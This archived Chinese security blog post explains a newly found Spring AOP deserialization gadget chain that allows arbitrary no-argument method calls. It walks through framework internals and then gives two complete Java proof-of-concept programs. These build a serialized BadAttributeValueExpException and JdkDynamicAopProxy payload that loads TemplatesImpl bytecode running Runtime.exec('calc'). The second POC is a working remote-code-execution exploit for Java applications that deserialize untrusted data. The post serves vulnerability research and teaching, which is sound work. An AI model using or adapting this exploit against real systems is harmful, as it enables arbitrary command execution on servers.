---
title: SpringAop新链实现任意无参方法调用
author: Infernity
blog_name: Infernity's Blog
blog_url: https://infernity.top/
source_url: https://infernity.top/2025/05/20/SpringAop%E6%96%B0%E9%93%BE%E5%AE%9E%E7%8E%B0%E4%BB%BB%E6%84%8F%E6%97%A0%E5%8F%82%E6%96%B9%E6%B3%95%E8%B0%83%E7%94%A8
published_at: '2025-05-20'
archived_at: '2026-12-28'
category: 01-web-security
tags:
- JAVA
summary: 环境和依赖jdk8u66 12345678910111213<dependencies> <dependency> <groupId>org.springframework.boot</groupId> <artifactId>spring-boot-starter-aop</artifactId&
license: 版权归原作者所有
content_hash: sha256:cbd4fb3aede58893569f427e5467cf67adfa8e01ad211c3698725e23e041759d
---

> **原文标题**：SpringAop新链实现任意无参方法调用
> **作者 / 博客**：Infernity（[Infernity's Blog](https://infernity.top/)）
> **原文链接**：<https://infernity.top/2025/05/20/SpringAop%E6%96%B0%E9%93%BE%E5%AE%9E%E7%8E%B0%E4%BB%BB%E6%84%8F%E6%97%A0%E5%8F%82%E6%96%B9%E6%B3%95%E8%B0%83%E7%94%A8>
> **发布日期**：2025-05-20 ｜ **归档日期**：2026-12-28
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 环境和依赖

jdk8u66

```xml
<dependencies>
    <dependency>
        <groupId>org.springframework.boot</groupId>
        <artifactId>spring-boot-starter-aop</artifactId>
        <version>2.7.18</version>
    </dependency>

    <dependency>
        <groupId>org.javassist</groupId>
        <artifactId>javassist</artifactId>
        <version>3.25.0-GA</version>
    </dependency>
</dependencies>
```

## AOP简单使用

先了解一点AOP的概念：

- 切面(Aspect): 公共功能的实现。如日志切面、权限切面、验签切面。给Java类使用`@Aspect`注释修饰，就能被AOP容器识别为切面
- 通知(Advice): 切面的具体实现，即切面类中的一个方法，根据放置的地方不同，可分为前置通知（Before）、后置通知（AfterReturning）、异常通知（AfterThrowing）、最终通知（After）与环绕通知（Around）
- 连接点(JoinPoint): 程序在运行过程中能够插入切面的地方。Spring只支持方法级的连接点，比如一个目标对象有5个方法，就有5个连接点
- 切点(PointCut): 用于定义通知应该应用到哪些连接点
- 引入(Introduction)：动态地为类添加新的接口实现

定义切面类`LoggingAspect`，下面的`logBefore`方法即一个通知(advice)，并将通知注册到了定义的切点`serviceLayer`

```java
package AOPtest;

import org.aspectj.lang.JoinPoint;
import org.aspectj.lang.annotation.Aspect;
import org.aspectj.lang.annotation.Before;
import org.aspectj.lang.annotation.Pointcut;
import org.springframework.stereotype.Component;

@Aspect
@Component
public class LoggingAspect {
    // 定义切点
    @Pointcut("execution(* AOPtest.*.*(..))")
    public void serviceLayer() {}

    // 在切点匹配的方法执行前应用通知
    @Before("serviceLayer()")
    public void logBefore(JoinPoint joinPoint) {
        System.out.println("Method Called: " + joinPoint.getSignature());
    }
}
```

`@Pointcut`使用规则匹配来定义通知(advice)要应用到哪些连接点(joint point，即方法)。

`execution`表示匹配方法的执行 ，第一个`*`号表示方法有任意返回值，`org.test.service`为匹配的包名 ，后面两个`*`表示包名下的所有类的所有方法 ，`(...)`表示方法的参数任意。

定义服务类：

```java
package AOPtest;

import org.springframework.stereotype.Service;

@Service
public class HelloService {
    public void sayHello() {
        System.out.println("hello");
    }
}
```

启动SpringBoot项目：

```java
package AOPtest;

import org.springframework.boot.SpringApplication;
import org.springframework.boot.autoconfigure.SpringBootApplication;
import org.springframework.context.ConfigurableApplicationContext;

@SpringBootApplication
public class Application {
    public static void main(String[] args) {
        ConfigurableApplicationContext context = SpringApplication.run(Application.class, args);
        HelloService service = context.getBean(HelloService.class);
        service.sayHello();
    }
}
```

![start](./images/01.webp)

成功通过AOP实现方法级别的hook

## 从AOP动态代理到方法拦截

`JdkDynamicAopProxy`这个类最初用于解决Jackson链的不稳定触发，这个类是JDK动态代理中的调用处理器，当代理对象Proxy调用方法时，会跳转到该类的invoke方法来处理。这个之前在讲Jackson链的时候讲过了。

```java
…………
target = targetSource.getTarget();
Class<?> targetClass = (target != null ? target.getClass() : null);

//获取此方法的拦截链
List<Object> chain = this.advised.getInterceptorsAndDynamicInterceptionAdvice(method, targetClass);

//检查拦截链是否为空。如果为空，我们可以退回到目标的直接反射调用，避免创建 MethodInvocation。
if (chain.isEmpty()) {
    // 我们可以跳过创建 MethodInvocation直接调用目标。
    // 注意，最终的调用者必须是 InvokerInterceptor，因此我们知道它只对目标进行反射操作，而没有热交换或花哨的代理。
    Object[] argsToUse = AopProxyUtils.adaptArgumentsIfNecessary(method, args);
    retVal = AopUtils.invokeJoinpointUsingReflection(target, method, argsToUse);
}
else {
    //我们需要创建一个方法调用……
    MethodInvocation invocation =
            new ReflectiveMethodInvocation(proxy, target, method, args, targetClass, chain);
    // 通过拦截器进入链接点
    retVal = invocation.proceed();
}
…………
```

在调用目标对象Target的方法之前，会检查这个方法是否有配置拦截链。在Jackson链中走的是`chain.isEmpty()`的情况，即未配置拦截链，直接通过反射来调用Target的方法。若配置了拦截链，则先通过拦截链的一层层处理，再到JoinPoint（即target的方法）。
`AdvisedSupport`是关于代理对象配置的，先看如何获取用于拦截链的`getInterceptorsAndDynamicInterceptionAdvice`方法：

![getInterceptorsAndDynamicInterceptionAdvice](./images/02.webp)

`readObject`会为`methodCache`分配一个空的Map，因此首次根据`MethodCacheKey`获取拦截链肯定得到null。继续来看470行的`getInterceptorsAndDynamicInterceptionAdvice`方法：

![getInterceptorsAndDynamicInterceptionAdvice2](./images/03.webp)

57行：从配置获取`Advisior`（包含有advice和决定advice作用位置匹配的过滤器）。

58行：有多少个`Advisor`拦截链`interceptorList`长度就有多少。

63行以后：判断是作用到PointCut的advice还是作用到Introduction的advice，但最终都是通过`registry.getInterceptors(advisor)`获取Interceptor合并到`interceptorList`中。

跟进101行的`DefaultAdvisorAdapterRegistry#getInterceptors`方法：

![getInterceptors](./images/04.webp)

82、83行：若advice是`MethodInterceptor`类型，直接加入拦截器中，顾名思义`MethodInterceptor`这个接口就是用于拦截前往target的方法调用，往其声明的`invoke`方法添加拦截时要处理的逻辑（如记录日志）即可。

```java
…………
else {
    //我们需要创建一个方法调用……
    MethodInvocation invocation =
            new ReflectiveMethodInvocation(proxy, target, method, args, targetClass, chain);
    // 通过拦截器进入链接点
    retVal = invocation.proceed();
}
```

回到`JdkDynamicAopProxy`，当chain不为空时，实例化`ReflectiveMethodInvocation`并调用其`proceed`方法：

![proceed](./images/05.webp)

`currentInterceptorIndex`指向当前拦截器在拦截链中的索引，若已经执行完所有拦截器（即索引已到达size-1），则直接`invokeJoinpoint`调用JoinPoint连接点的方法（即target的方法）。如果当前advice是根据规则动态匹配方法的，则先判断当前方法是否匹配到，若匹配到则调用拦截器的invoke方法。

## Advice调用切面方法

![image](./images/06.webp)

现在思考一下第一节AOP的案例最后advice是怎么调用到我们自定义的切面方法呢，我们只是定义了一个接受`JoinPoint`参数的方法，然后用`@Before`注释了该方法。可以猜测框架保存了这个Method，最后用反射调用，传入匹配到的JoinPoint作为参数。

接下来就要看`AbstractAspectJAdvice`这个抽象类，上面提到的几个通知类型都是它的子类（包括Before、After、AfterReturning、AfterThrowing、Around）

![AbstractAspectJAdvice](./images/07.webp)

这里以最简单的`AspectJAfterAdvice`类里的invoke方法举例：

![AspectJAfterAdvice](./images/08.webp)

先调用`proceed`方法让拦截链继续传递到下一个拦截器，最后再`invokeAdviceMethod`调用拦截逻辑

![invokeAdviceMethod](./images/09.webp)

最终走到`invokeAdviceMethodWithGivenArgs`：

![invokeAdviceMethodWithGivenArgs](./images/10.webp)

这里是直接在AOP依赖下的一个sink点，有着反射执行任意方法的能力，操作空间很大。`aspectJAdviceMethod`即advice对应的方法（如上面我们自己写的`logBefore`方法），这里利用`Method#invoke`反射调用了这个方法。但是Method类并没有实现Serializable接口，`aspectJAdviceMethod`属性也是由`transient`修饰。
Method实际上是readObject时通过反射恢复的：

```java
this.aspectJAdviceMethod = this.declaringClass.getMethod(this.methodName, this.parameterTypes);
```

再回到刚刚那个图，最后一行，调用对象由`this.aspectInstanceFactory.getAspectInstance()`获取，有多个实例工厂类，这些都可能是我们反序列化链子的出口。

![Factory](./images/11.webp)

**SimpleAspectInstanceFactory#getAspectInstance：**

![SimpleAspectInstanceFactory](./images/12.webp)

直接反射调用的无参构造器，可惜这个类不能序列化，否则可以考虑打`ClassPathXmlApplicationContext` 。

**SingletonAspectInstanceFactory#getAspectInstance：**

![SingletonAspectInstanceFactory](./images/13.webp)

单例工厂，直接返回对象 ，并且可以被序列化。

**SimpleBeanFactoryAwareAspectInstanceFactory#getAspectInstance：**

![SimpleBeanFactoryAwareAspectInstanceFactory](./images/14.webp)

由Bean工厂创建。

因此能利用的只有单例工厂了。现在反射调用方法的三要素**Method**和**调用对象**都齐了，只剩**参数**了。

回到`invokeAdviceMethod`方法：

![invokeAdviceMethod2](./images/15.webp)

跟进`argBinding`方法：

![argBinding](./images/16.webp)

**jpMatch**来自`getJoinPointMatch`方法：

![getJoinPointMatch](./images/17.webp)

没找到可以调用`ProxyMethodInvocation#setUserAttribute`的地方，又想到是否有拦截器可以拦截时添加这一属性，翻了一圈没找到，所以目前只能调用无参方法了。

## 任意无参方法调用

```java
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.*;
import org.springframework.aop.aspectj.AspectJExpressionPointcut;
import org.springframework.aop.aspectj.AspectJMethodBeforeAdvice;
import org.springframework.aop.aspectj.SingletonAspectInstanceFactory;
import org.springframework.aop.framework.AdvisedSupport;

import javax.management.BadAttributeValueExpException;
import javax.xml.transform.Templates;
import java.io.*;
import java.lang.reflect.*;
import java.util.Base64;

public class POC {
    public static void main(String[] args) throws Exception {
        byte[] bytes = getshortclass("calc");
        Templates templates = (Templates) getTemplates(bytes);

        SingletonAspectInstanceFactory factory = new SingletonAspectInstanceFactory(templates);
        Method m = TemplatesImpl.class.getMethod("newTransformer");
        AspectJMethodBeforeAdvice advice = new AspectJMethodBeforeAdvice(m, new AspectJExpressionPointcut(), factory);

        AdvisedSupport advisedSupport = new AdvisedSupport();
        advisedSupport.addAdvice(advice);

        //动态代理
        Constructor constructor = Class.forName("org.springframework.aop.framework.JdkDynamicAopProxy").getConstructor(AdvisedSupport.class);
        constructor.setAccessible(true);
        InvocationHandler handler = (InvocationHandler) constructor.newInstance(advisedSupport);
        Object proxy = Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(), new Class[]{Serializable.class}, handler);

        //触发toString
        BadAttributeValueExpException val = new BadAttributeValueExpException(null);
        setValue(val, "val", proxy);

        String a = serialize(val);
        unserialize(a);
    }

    public static void setValue(Object obj, String name, Object value) throws Exception{
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }

    //提供需要序列化的类，返回base64后的字节码
    public static String serialize(Object obj) throws IOException {
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(byteArrayOutputStream);
        objectOutputStream.writeObject(obj);
        String poc = Base64.getEncoder().encodeToString(byteArrayOutputStream.toByteArray());
        return poc;
    }

    //提供base64后的字节码，进行反序列化
    public static void unserialize(String exp) throws IOException,ClassNotFoundException{
        byte[] bytes = Base64.getDecoder().decode(exp);
        ByteArrayInputStream byteArrayInputStream = new ByteArrayInputStream(bytes);
        ObjectInputStream objectInputStream = new ObjectInputStream(byteArrayInputStream);
        objectInputStream.readObject();
    }

    public static Object getTemplates(byte[] bytes) throws Exception {
        Templates templates = new TemplatesImpl();
        setValue(templates, "_bytecodes", new byte[][]{bytes});
        setValue(templates, "_name", "PC016");
        setValue(templates, "_tfactory", new TransformerFactoryImpl());  //这里自己改呗
        return templates;
    }

    //一个短的命令执行class，用javassist写的
    public static byte[] getshortclass(String cmd) throws CannotCompileException, IOException, NotFoundException {
        ClassPool pool = ClassPool.getDefault();
        CtClass clazz = pool.makeClass("a");
        CtClass superClass = pool.get(AbstractTranslet.class.getName());
        clazz.setSuperclass(superClass);
        CtConstructor constructor = new CtConstructor(new CtClass[]{}, clazz);
        constructor.setBody("Runtime.getRuntime().exec(\""+cmd+"\");");
        clazz.addConstructor(constructor);
        byte[] bytes = clazz.toBytecode();
        return bytes;
    }
}
```

直接这样写，运行会报错：

![error](./images/18.webp)

全局搜这个报错，在ExposeInvocationInterceptor.java

![ExposeInvocationInterceptor](./images/19.webp)

**MethodInvocation**是空的，也就是在**JdkDynamicAopProxy**中实例化的**ReflectiveMethodInvocation**，那**MethodInvocation**跑哪去了呢？

再看一眼报错所在的类**ExposeInvocationInterceptor**——也是一个拦截器。

![invoke](./images/20.webp)

`invoke`方法刚好把**MethodInvocation**设置进当前上下文进程类。所以只需多往advice链里注册个`ExposeInvocationInterceptor`即可。
注意由于是链式调用，需要先注册这个**interceptor**，再注册**advice**。

## POC

```java
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.*;
import org.springframework.aop.aspectj.AspectJExpressionPointcut;
import org.springframework.aop.aspectj.AspectJMethodBeforeAdvice;
import org.springframework.aop.aspectj.SingletonAspectInstanceFactory;
import org.springframework.aop.framework.AdvisedSupport;
import org.springframework.aop.interceptor.ExposeInvocationInterceptor;

import javax.management.BadAttributeValueExpException;
import javax.xml.transform.Templates;
import java.io.*;
import java.lang.reflect.*;
import java.util.Base64;

public class POC {
    public static void main(String[] args) throws Exception {
        byte[] bytes = getshortclass("calc");
        Templates templates = (Templates) getTemplates(bytes);

        SingletonAspectInstanceFactory factory = new SingletonAspectInstanceFactory(templates);
        Method m = TemplatesImpl.class.getMethod("newTransformer");
        AspectJMethodBeforeAdvice advice = new AspectJMethodBeforeAdvice(m, new AspectJExpressionPointcut(), factory);

        Constructor<?> c = ExposeInvocationInterceptor.class.getDeclaredConstructors()[0];
        c.setAccessible(true);
        ExposeInvocationInterceptor interceptor = (ExposeInvocationInterceptor) c.newInstance();

        AdvisedSupport advisedSupport = new AdvisedSupport();
        advisedSupport.addAdvice(interceptor);
        advisedSupport.addAdvice(advice);

        //动态代理
        Constructor constructor = Class.forName("org.springframework.aop.framework.JdkDynamicAopProxy").getConstructor(AdvisedSupport.class);
        constructor.setAccessible(true);
        InvocationHandler handler = (InvocationHandler) constructor.newInstance(advisedSupport);
        Object proxy = Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(), new Class[]{Serializable.class}, handler);

        //触发toString
        BadAttributeValueExpException val = new BadAttributeValueExpException(null);
        setValue(val, "val", proxy);

        String a = serialize(val);
        unserialize(a);
    }

    public static void setValue(Object obj, String name, Object value) throws Exception{
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }

    //提供需要序列化的类，返回base64后的字节码
    public static String serialize(Object obj) throws IOException {
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(byteArrayOutputStream);
        objectOutputStream.writeObject(obj);
        String poc = Base64.getEncoder().encodeToString(byteArrayOutputStream.toByteArray());
        return poc;
    }

    //提供base64后的字节码，进行反序列化
    public static void unserialize(String exp) throws IOException,ClassNotFoundException{
        byte[] bytes = Base64.getDecoder().decode(exp);
        ByteArrayInputStream byteArrayInputStream = new ByteArrayInputStream(bytes);
        ObjectInputStream objectInputStream = new ObjectInputStream(byteArrayInputStream);
        objectInputStream.readObject();
    }

    public static Object getTemplates(byte[] bytes) throws Exception {
        Templates templates = new TemplatesImpl();
        setValue(templates, "_bytecodes", new byte[][]{bytes});
        setValue(templates, "_name", "PC016");
        setValue(templates, "_tfactory", new TransformerFactoryImpl());  //这里自己改呗
        return templates;
    }

    //一个短的命令执行class，用javassist写的
    public static byte[] getshortclass(String cmd) throws CannotCompileException, IOException, NotFoundException {
        ClassPool pool = ClassPool.getDefault();
        CtClass clazz = pool.makeClass("a");
        CtClass superClass = pool.get(AbstractTranslet.class.getName());
        clazz.setSuperclass(superClass);
        CtConstructor constructor = new CtConstructor(new CtClass[]{}, clazz);
        constructor.setBody("Runtime.getRuntime().exec(\""+cmd+"\");");
        clazz.addConstructor(constructor);
        byte[] bytes = clazz.toBytecode();
        return bytes;
    }
}
```

![calc](./images/21.webp)

调用链：

```
JdkDynamicAopProxy.invoke()->
ReflectiveMethodInvocation.proceed()->
AspectJAroundAdvice->invoke->
org.springframework.aop.aspectj.AbstractAspectJAdvice.invokeAdviceMethod()->
method.invoke()
```

参考文章：<https://xz.aliyun.com/news/17640>
